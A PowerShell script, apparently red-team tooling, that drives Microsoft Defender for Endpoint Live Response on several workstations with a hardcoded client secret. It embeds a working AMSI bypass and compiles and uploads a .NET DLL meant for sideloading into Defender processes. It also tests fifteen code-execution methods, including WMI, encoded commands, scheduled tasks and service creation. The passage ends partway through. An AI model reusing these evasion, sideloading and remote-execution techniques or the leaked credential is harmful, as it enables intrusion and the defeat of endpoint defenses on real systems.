# ============================================================
# ITER17 — 3-MACHINE PARALLEL CONSOLIDATED TESTS (v2)
# Test A: Mega execution consolidation (all methods + delivery + context)
# Test B: Cross-session breakaway persistence + reuse ON MEMORY (no reinjection)
# Test C: Cross-reboot DLL sideloading (.NET assembly) + reuse via Reflection
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
    ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
}

Write-Host "=== ITER17 3-MACHINE PARALLEL v2 ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# ============================================================
# AUTH + HELPERS
# ============================================================
$tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout=300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i17_$testName"
        Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE_SESSION - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] SUBMIT_ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-LR {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$scriptName, [string]$argsValue='', [int]$timeout=180)
    Ensure-Token
    $params = @(@{key='ScriptName';value=$scriptName})
    if ($argsValue) { $params += @{key='Args';value=$argsValue} }
    $body = @{
        Comment  = "i17_$testName"
        Commands = @(@{ type='RunScript'; params=$params })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] $scriptName on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 3; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') { Start-Sleep 30 } else { Write-Host "[$testName] ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $s = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($s.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($s.status)"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output -replace '\\n',"`n" -replace '\\u0000','' } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output; return @{ Status=$s.status; Output=$output }
            }
        } catch {}
    }
    return @{ Status='TIMEOUT'; Output='' }
}

function Run-MultiCmd {
    param([string]$testName, [string]$machineId, [string]$machineName, [array]$commands, [int]$timeout=300)
    Ensure-Token
    $body = @{ Comment="i17_$testName"; Commands=$commands } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] MULTI-CMD ($($commands.Count)) on $machineName $(Get-Date -Format 'HH:mm:ss')"
    try { $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body; $actionId = $resp.id }
    catch { return @{ Status='SUBMIT_FAIL'; Output="$_" } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $s = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($s.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                $outputs = @()
                for ($i = 0; $i -lt $commands.Count; $i++) {
                    try {
                        $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$i)" -Headers $script:headers
                        $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                        if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                        if ($raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $outputs += $p.script_output } else { $outputs += $raw }
                    } catch { $outputs += "FETCH_ERR_$i" }
                }
                $combined = $outputs -join "`n---MULTI_SEP---`n"
                Write-Host $combined; return @{ Status=$s.status; Output=$combined }
            }
        } catch {}
    }
    return @{ Status='TIMEOUT'; Output='' }
}

function Run-AH {
    param([string]$name, [string]$query)
    Ensure-Token
    Write-Host "[AH_$name]"
    try {
        $body = @{ Query = $query } | ConvertTo-Json
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $body
        Write-Host "  Rows: $($r.Results.Count)"
        foreach ($row in $r.Results) {
            $vals = ($row.PSObject.Properties | ForEach-Object { "$($_.Name)=$($_.Value)" }) -join ' | '
            Write-Host "  $vals"
        }
        return $r.Results
    } catch { Write-Host "  AH_ERR: $_"; return @() }
}

$results = @{}

# ============================================================
# PHASE 0: DISCOVER ONLINE MACHINES
# ============================================================
Write-Host "`n========================================="
Write-Host "PHASE 0: MACHINE DISCOVERY"
Write-Host "========================================="

$onlineMachines = @{}
Ensure-Token
try {
    $ahQ = "DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any ('ws1','ws2','ws3','ws4') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp, SensorHealthState"
    $ahBody = @{ Query = $ahQ } | ConvertTo-Json
    $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body $ahBody
    foreach ($row in $ahR.Results) {
        $name = ($row.DeviceName -replace '\..*$','').ToLower()
        $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
        Write-Host "  $name : ${ago}min ago health=$($row.SensorHealthState)"
        if ($allMachines.ContainsKey($name) -and $ago -lt 30) { $onlineMachines[$name] = $allMachines[$name] }
    }
} catch { Write-Host "  AH ERR: $_" }

# Fallback: lastSeen API
foreach ($name in ($allMachines.Keys | Sort-Object)) {
    if ($onlineMachines.ContainsKey($name)) { continue }
    Ensure-Token
    try {
        $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
        $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($m.lastSeen).ToUniversalTime()).TotalMinutes)
        if ($agoMin -lt 30) { $onlineMachines[$name] = $allMachines[$name]; Write-Host "  $name : API lastSeen ${agoMin}min ONLINE" }
    } catch {}
}

Write-Host "ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"
if ($onlineMachines.Count -lt 2) {
    Write-Host "NEED AT LEAST 2 MACHINES - waiting 5min..."
    Start-Sleep 300
    Ensure-Token
    try {
        $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query="DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any ('ws1','ws2','ws3','ws4') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp"}|ConvertTo-Json)
        foreach ($row in $ahR.Results) {
            $name = ($row.DeviceName -replace '\..*$','').ToLower()
            $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
            if ($allMachines.ContainsKey($name) -and $ago -lt 30 -and -not $onlineMachines.ContainsKey($name)) { $onlineMachines[$name] = $allMachines[$name] }
        }
    } catch {}
    Write-Host "RETRY ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"
}

# Assign machines — prefer ws1/ws2/ws3 (PPL=0x00)
$wsPool = $onlineMachines.Keys | Sort-Object
$machA = $null; $machAId = $null
$machB = $null; $machBId = $null
$machC = $null; $machCId = $null

if ($wsPool.Count -ge 3) {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $wsPool[1]; $machBId = $onlineMachines[$machB]
    $machC = $wsPool[2]; $machCId = $onlineMachines[$machC]
} elseif ($wsPool.Count -eq 2) {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $wsPool[1]; $machBId = $onlineMachines[$machB]
    $machC = $wsPool[0]; $machCId = $onlineMachines[$machC]
    Write-Host "NOTE: 2 machines — reusing $machA for Test C (sequential after A)"
} elseif ($wsPool.Count -eq 1) {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $machA; $machBId = $machAId
    $machC = $machA; $machCId = $machAId
    Write-Host "NOTE: 1 machine — all tests sequential on $machA"
} else { Write-Host "NO MACHINES ONLINE"; exit 1 }

Write-Host "TEST A (Execution): $machA"
Write-Host "TEST B (Breakaway): $machB"
Write-Host "TEST C (DLL Sideload): $machC"

# Cancel active sessions
$uniqueIds = @($machAId, $machBId, $machCId) | Sort-Object -Unique
foreach ($mid in $uniqueIds) {
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and status eq 'InProgress'" -Headers $script:headers
        foreach ($a in $acts.value) {
            Write-Host "  Cancelling $($a.id) on $mid"
            Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null
        }
    } catch {}
}
Start-Sleep 10

# ============================================================
# AMSI BYPASS PREFIX
# ============================================================
$amsi = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI_BYPASS: Context zeroed"}}catch{Write-Output "AMSI_ERR: $_"}
'@

# ============================================================
# C0: LOCAL DLL COMPILE + LIBRARY UPLOAD (pre-flight)
# ============================================================
Write-Host "`n========================================="
Write-Host "C0: LOCAL DLL COMPILE + LIBRARY UPLOAD"
Write-Host "========================================="

$c0_cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class I17Sideload {
    // === STATIC CONSTRUCTOR — fires on first type access ===
    // If MsSense/Defender LoadLibrary's our DLL and CLR initializes it,
    // this writes a canary proving automatic passive sideload
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string user = WindowsIdentity.GetCurrent().Name;
                string time = DateTime.UtcNow.ToString("o");
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD_CANARY: proc=" + proc + " pid=" + pid + " user=" + user + " time=" + time +
                    " parent=" + GetParentName());
            }
        } catch { }
    }
    static string GetParentName() {
        try {
            var p = System.Management.ManagementObjectSearcher.CreateObjRef(typeof(object));
            return "unknown";
        } catch { return "unknown"; }
    }

    // === DLL PROXY — forward to real version.dll ===
    // These P/Invoke declarations call the REAL version.dll functions.
    // If MsSense loads OUR version.dll, we can forward calls to the real one.
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int RealGetFileVersionInfoSizeW(string lptstrFilename, out int lpdwHandle);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool RealGetFileVersionInfoW(string lptstrFilename, int dwHandle, int dwLen, IntPtr lpData);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr pBlock, string lpSubBlock, out IntPtr lplpBuffer, out int puLen);

    // === KERNEL32 for process probing ===
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    static extern int GetLastError();

    // === PROXY TEST — call real version.dll via our DLL ===
    public static string ProxyTest(string targetExe) {
        try {
            int handle;
            int size = RealGetFileVersionInfoSizeW(targetExe, out handle);
            if (size > 0) {
                IntPtr buf = Marshal.AllocHGlobal(size);
                bool ok = RealGetFileVersionInfoW(targetExe, 0, size, buf);
                string result = "PROXY_OK: target=" + targetExe + " size=" + size + " info=" + ok;
                if (ok) {
                    IntPtr ptr; int len;
                    if (RealVerQueryValueW(buf, @"\", out ptr, out len)) {
                        result += " verblock_len=" + len;
                    }
                }
                Marshal.FreeHGlobal(buf);
                return result;
            }
            return "PROXY_NOVERSION: target=" + targetExe + " size=" + size;
        } catch (Exception ex) {
            return "PROXY_ERR: " + ex.Message;
        }
    }

    public static string Execute() {
        var proc = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + proc.Id +
               " parent=" + GetParentProcessName(proc.Id) +
               " time=" + DateTime.UtcNow.ToString("o") +
               " canary=I17DLL";
    }
    public static string GetContext() {
        var proc = Process.GetCurrentProcess();
        string privs = "unknown";
        try {
            var ti = new System.Security.Principal.WindowsPrincipal(WindowsIdentity.GetCurrent());
            privs = ti.IsInRole(WindowsBuiltInRole.Administrator) ? "ADMIN" : "NON_ADMIN";
        } catch { }
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name +
               " PID=" + proc.Id +
               " HOST=" + System.Net.Dns.GetHostName() +
               " PARENT=" + GetParentProcessName(proc.Id) +
               " ADMIN=" + privs +
               " LANG=FULL";
    }
    static string GetParentProcessName(int pid) {
        try {
            using (var searcher = new System.Management.ManagementObjectSearcher(
                "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid)) {
                foreach (var obj in searcher.Get()) {
                    int ppid = Convert.ToInt32(obj["ParentProcessId"]);
                    return Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                }
            }
        } catch { }
        return "unknown";
    }
    public static string ProbeProcess(int pid) {
        uint[] masks = {0x1FFFFF, 0x20, 0x10, 0x2, 0x1000, 0x800, 0x1};
        string[] names = {"ALL_ACCESS","VM_WRITE","VM_READ","CREATE_THREAD","QUERY_LIMITED","SUSPEND_RESUME","TERMINATE"};
        string result = "PROBE_PID=" + pid;
        for (int i = 0; i < masks.Length; i++) {
            IntPtr h = OpenProcess(masks[i], false, pid);
            int err = GetLastError();
            result += " " + names[i] + "=" + (h != IntPtr.Zero ? "GRANTED" : "DENIED("+err+")");
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return result;
    }
    public static string WriteMarker(string path, string data) {
        try {
            File.WriteAllText(path, data);
            return "MARKER_WRITTEN: " + path + " size=" + new FileInfo(path).Length;
        } catch (Exception ex) {
            return "MARKER_ERR: " + ex.Message;
        }
    }
}
'@

$localDllPath = Join-Path $PSScriptRoot "i17_sideload.dll"
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory = $false
    $cp.OutputAssembly = $localDllPath
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $compResult = $prov.CompileAssemblyFromSource($cp, $c0_cs)
    if ($compResult.Errors.Count -gt 0) {
        foreach ($e in $compResult.Errors) { Write-Host "  C0_ERR: $($e.ErrorText)" }
    } else {
        Write-Host "  C0_COMPILED: $localDllPath size=$((Get-Item $localDllPath).Length)"
    }
} catch { Write-Host "  C0_COMPILE_FAIL: $_" }

# Upload to Library API
if (Test-Path $localDllPath) {
    Ensure-Token
    try {
        Add-Type -AssemblyName System.Net.Http
        $httpClient = [System.Net.Http.HttpClient]::new()
        $httpClient.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('Bearer', ($script:headers.Authorization -replace '^Bearer ',''))
        $multiContent = [System.Net.Http.MultipartFormDataContent]::new()
        $fileBytes = [IO.File]::ReadAllBytes($localDllPath)
        $fileContent = [System.Net.Http.ByteArrayContent]::new($fileBytes)
        $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::new('application/octet-stream')
        $multiContent.Add($fileContent, 'file', 'i17_sideload.dll')
        $paramJson = '{"Description":"iter17 .NET sideload assembly","HasParameters":false,"OverrideIfExists":true}'
        $paramContent = [System.Net.Http.StringContent]::new($paramJson, [System.Text.Encoding]::UTF8, 'application/json')
        $multiContent.Add($paramContent, 'ParametersJson')
        $uploadResult = $httpClient.PostAsync("$baseUri/api/libraryfiles", $multiContent).Result
        Write-Host "  C0_UPLOAD: $($uploadResult.StatusCode)"
        $httpClient.Dispose()
    } catch { Write-Host "  C0_UPLOAD_ERR: $_" }
}

# ============================================================
# TEST A: MEGA EXECUTION CONSOLIDATION
# ============================================================
Write-Host "`n######################################################"
Write-Host "# TEST A: MEGA EXECUTION CONSOLIDATION [$machA]"
Write-Host "######################################################"

# A1: Context Baseline
$a1_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== CONTEXT_BASELINE ==="
Write-Output "HOST: $(hostname)"
Write-Output "USER: $(whoami)"
Write-Output "PID: $PID"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXEC_POLICY: $(Get-ExecutionPolicy)"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if ($gp) {
    $gpProc = Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue
    Write-Output "GRANDPARENT: $($gpProc.ProcessName) PID=$($gp.ParentProcessId)"
}
$privs = whoami /priv 2>&1
$en = ($privs | Select-String 'Enabled' | Measure-Object).Count
$dis = ($privs | Select-String 'Disabled' | Measure-Object).Count
Write-Output "PRIVS: enabled=$en disabled=$dis total=$($en+$dis)"
$os = Get-CimInstance Win32_OperatingSystem
Write-Output "OS: $($os.Caption) Build=$($os.BuildNumber)"
Write-Output "BOOT: $($os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
try { $rt = (Get-MpPreference).DisableRealtimeMonitoring; Write-Output "RT_DISABLED: $rt" } catch {}
try { $tp = (Get-MpComputerStatus).IsTamperProtected; Write-Output "TAMPER: $tp" } catch {}
$dl = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads' -EA SilentlyContinue
Write-Output "DOWNLOADS: $($dl.Count) files"
$ps = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs' -EA SilentlyContinue
Write-Output "PSSCRIPTOUTPUTS: $($ps.Count) files"
Write-Output "*** CONTEXT_DONE ***"
'@
$results['A1_CONTEXT'] = Run-B64 -testName 'A1_CONTEXT' -machineId $machAId -machineName $machA -code $a1_code -timeout 180
Start-Sleep 15

# A2: 15 Execution Methods + AMSI
$a2_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== 15_EXEC_METHODS ==="
Write-Output "HOST=$(hostname) USER=$(whoami) PID=$PID LANG=$($ExecutionContext.SessionState.LanguageMode)"

# M1: Direct PS
Write-Output "M1_DIRECT: $(whoami) PID=$PID"
# M2: ScriptBlock::Create
$sb=[ScriptBlock]::Create('$p=whoami /priv 2>&1;Write-Output "M2_SCRIPTBLOCK: priv_count=$((($p|Select-String Enabled|Measure).Count))"'); & $sb
# M3: IEX
Write-Output "M3_IEX: $(IEX '(Get-CimInstance Win32_OperatingSystem).Caption -replace ''Microsoft Windows '',''''')"
# M4: cmd.exe
$m4=cmd.exe /c "echo M4_CMD_OK  | hostname" 2>&1; Write-Output "M4_CMD: $($m4 -join ' ')"
# M5: Nested PS
$m5=powershell.exe -NoP -C "Write-Output 'M5_NESTED:OK PID=$PID HOST=$(hostname)'" 2>&1; Write-Output "M5_NESTED: $($m5 -join ' ')"
# M6: .NET Process
try {
    $psi=New-Object Diagnostics.ProcessStartInfo;$psi.FileName='cmd.exe';$psi.Arguments='/c echo M6_DOTNET_OK'
    $psi.UseShellExecute=$false;$psi.RedirectStandardOutput=$true;$psi.CreateNoWindow=$true
    $p=[Diagnostics.Process]::Start($psi);$m6=$p.StandardOutput.ReadToEnd();$p.WaitForExit()
    Write-Output "M6_PROCESS: $($m6.Trim())"
} catch { Write-Output "M6_ERR: $_" }
# M7: WMI
try {
    $f7="C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m7_$(Get-Random).txt"
    ([wmiclass]"Win32_Process").Create("cmd /c hostname > `"$f7`"")|Out-Null; Start-Sleep 2
    $m7=Get-Content $f7 -EA SilentlyContinue; Remove-Item $f7 -EA SilentlyContinue
    Write-Output "M7_WMI: $m7"
} catch { Write-Output "M7_ERR: $_" }
# M8: Start-Process
try {
    $f8="C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m8_$(Get-Random).txt"
    Start-Process cmd.exe -ArgumentList "/c echo M8_STARTPROC_OK > `"$f8`"" -Wait -NoNewWindow; Start-Sleep 1
    $m8=Get-Content $f8 -EA SilentlyContinue; Remove-Item $f8 -EA SilentlyContinue
    Write-Output "M8_STARTPROC: $($m8.Trim())"
} catch { Write-Output "M8_ERR: $_" }
# M9: EncodedCommand
$enc=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M9_ENCODED:OK"'))
$m9=powershell.exe -NoP -EncodedCommand $enc 2>&1; Write-Output "M9_ENCODED: $($m9 -join ' ')"
# M10: Add-Type Reflection
try {
    Add-Type -TypeDefinition 'using System; public class M10T { public static string R() { return "M10_REFLECT:PID=" + System.Diagnostics.Process.GetCurrentProcess().Id; } }' -Language CSharp
    Write-Output "M10_REFLECT: $([M10T]::R())"
} catch { Write-Output "M10_ERR: $_" }
# M11: File+DotSource
try {
    $f11="C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m11_$(Get-Random).ps1"
    Set-Content $f11 'Write-Output "M11_FILESRC:OK PID=$PID"'; . $f11; Remove-Item $f11 -EA SilentlyContinue
} catch { Write-Output "M11_ERR: $_" }
# M12: DotSource Inline
. ([ScriptBlock]::Create('Write-Output "M12_DOTSRC_INLINE:OK"'))
# M13: WScript.Shell COM
try {
    $ws=New-Object -COM WScript.Shell; $ex=$ws.Exec('cmd /c whoami')
    do{Start-Sleep -ms 100}while($ex.Status -eq 0); Write-Output "M13_WSCRIPT: $($ex.StdOut.ReadAll().Trim())"
} catch { Write-Output "M13_ERR: $_" }
# M14: Scheduled Task
try {
    schtasks /create /tn i17m14 /tr "cmd /c echo M14_OK > C:\Temp\m14.txt" /sc once /st 00:00 /f 2>&1|Out-Null
    schtasks /run /tn i17m14 2>&1|Out-Null; Start-Sleep 3
    $m14=Get-Content C:\Temp\m14.txt -EA SilentlyContinue
    schtasks /delete /tn i17m14 /f 2>&1|Out-Null; Remove-Item C:\Temp\m14.txt -EA SilentlyContinue
    Write-Output "M14_SCHTASK: $($m14.Trim())"
} catch { Write-Output "M14_ERR: $_" }
# M15: Service
try {
    sc.exe create i17m15 binPath= "cmd /c echo M15_SVC_OK > C:\Temp\m15.txt" type= own start= demand 2>&1|Out-Null
    sc.exe start i17m15 2>&1|Out-Null; Start-Sleep 2
    $m15=Get-Content C:\Temp\m15.txt -EA SilentlyContinue
    sc.exe delete i17m15 2>&1|Out-Null; Remove-Item C:\Temp\m15.txt -EA SilentlyContinue
    Write-Output "M15_SERVICE: $m15"
} catch { Write-Output "M15_ERR: $_" }
Write-Output "*** 15_METHODS_COMPLETE ***"
'@
$results['A2_15METHODS'] = Run-B64 -testName 'A2_15METHODS' -machineId $machAId -machineName $machA -code $a2_code -timeout 300
Start-Sleep 15

# A3a: Args-only (forbidden chars)
$results['A3a_ARGS'] = Run-LR -testName 'A3a_ARGS' -machineId $machAId -machineName $machA -scriptName 'st3_argsforbidden.ps1' -argsValue '$h=@{}; $h[''k'']=''v''; @(1,2,3) | % { $h["i$_"]=$_ }; $h.GetEnumerator() | % { Write-Output "$($_.Key)=$($_.Value)" }; Write-Output "ARGS_HOST=$(hostname) PID=$PID USER=$(whoami)"'
Start-Sleep 15

# A3b: Multi-command API (2x RunScript in single call)
$b64_mc1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD1: pid=$PID host=$(hostname)"'))
$b64_mc2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD2: pid=$PID lang=$($ExecutionContext.SessionState.LanguageMode)"'))
$multiCmds = @(
    @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64_mc1}) },
    @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64_mc2}) }
)
$results['A3b_MULTI'] = Run-MultiCmd -testName 'A3b_MULTI' -machineId $machAId -machineName $machA -commands $multiCmds
Start-Sleep 15

# A3c: PutFile + RunScript chain (single API call)
$b64_pf = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PUTFILE_RUN: pid=$PID host=$(hostname) user=$(whoami)"'))
$pfCmds = @(
    @{ type='PutFile'; params=@(@{key='FileName';value='st3_b64exec.ps1'}) },
    @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64_pf}) }
)
